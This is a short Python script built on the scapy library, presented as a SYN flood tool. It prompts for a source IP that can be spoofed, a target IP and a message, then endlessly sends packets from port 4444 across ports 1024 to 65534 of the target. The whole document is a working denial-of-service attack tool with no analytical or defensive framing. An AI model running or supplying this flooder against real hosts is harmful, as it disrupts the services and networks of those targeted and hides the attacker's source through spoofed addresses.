#!/usr/bin/python

from scapy.all import *

def synFlood(src, tgt,message):
    for dport in range(1024, 65535):
        IPlayer = IP(src=src, dst=tgt)
        TCPlayer = TCP(sport=4444, dport=dport)
        RAWlayer = Raw(load=message)
        pkt = IPlayer/TCPlayer/RAWlayer
        send(pkt)

source = input("[*] Enter the source IP address: ")
target = input("[*] Enter the target IP address: ")
message = input("[*] Enter the message to send: ")

while True:
    synFlood(source,target,message)